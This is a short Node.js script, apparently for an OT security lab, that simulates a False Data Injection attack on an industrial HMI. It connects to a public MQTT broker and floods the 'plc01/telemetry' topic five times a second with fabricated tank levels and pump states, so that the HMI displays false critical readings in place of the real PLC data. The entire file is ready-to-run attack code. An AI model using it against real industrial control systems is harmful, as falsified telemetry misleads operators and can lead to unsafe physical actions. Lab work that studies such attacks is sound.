const mqtt = require('mqtt');

// Connect to the same broker your HMI uses
const client = mqtt.connect('mqtt://test.mosquitto.org');
const TARGET_TOPIC = 'plc01/telemetry';

console.log("--- 🔴 ATTACK SIMULATION INITIATED 🔴 ---");
console.log("Targeting System: OT Lab HMI");
console.log("Attack Type: False Data Injection (FDI)");

let attackActive = true;

client.on('connect', () => {
    console.log(">> Connected to Industrial Network");
    
    // Start the attack loop
    setInterval(() => {
        if (!attackActive) return;

        // ATTACK PAYLOAD:
        // We will inject data showing that ALL tanks are at CRITICAL levels (99-100%)
        // or dangerously low, ignoring the real physics.
        
        // Simulating 6 tanks in critical state
        const fakeData = Array.from({ length: 6 }, (_, i) => ({
            id: i + 1,
            level: Math.random() > 0.5 ? 99 : 1, // Randomly mostly full or empty
            setpoint: 50,
            pump: Math.random() > 0.5, // Randomly toggling pumps
            fillMode: false
        }));

        const payload = JSON.stringify(fakeData);

        // Flooding the topic: 
        // We publish slightly faster than the real PLC (e.g., 200ms vs 1000ms)
        // This causes the HMI to flicker between real and fake data.
        client.publish(TARGET_TOPIC, payload);
        
        console.log(`[INJECTING] Malicious Payload Sent...`);

    }, 200); // Attack frequency (5 times per second)
});

// Handle graceful shutdown
process.on('SIGINT', () => {
    console.log("\n--- Attack Stopped ---");
    client.end();
    process.exit();
});